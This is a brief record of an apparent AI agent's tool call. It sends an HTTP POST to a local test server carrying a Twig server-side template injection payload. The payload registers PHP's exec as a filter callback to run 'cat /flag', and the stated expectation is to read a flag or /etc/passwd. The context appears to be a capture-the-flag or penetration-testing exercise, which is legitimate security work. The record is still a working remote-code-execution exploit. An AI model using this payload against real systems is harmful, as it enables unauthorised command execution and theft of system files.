# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, response contains flag string or /etc/passwd content if registerUndefinedFilterCallback works","directly_call_identifier":"twig_ssti_cve_5732","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name={{_self.env.registerUndefinedFilterCallback(\"exec\")}}{{_self.env.getFilter(\"cat /flag\")}}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8080/"}}
```

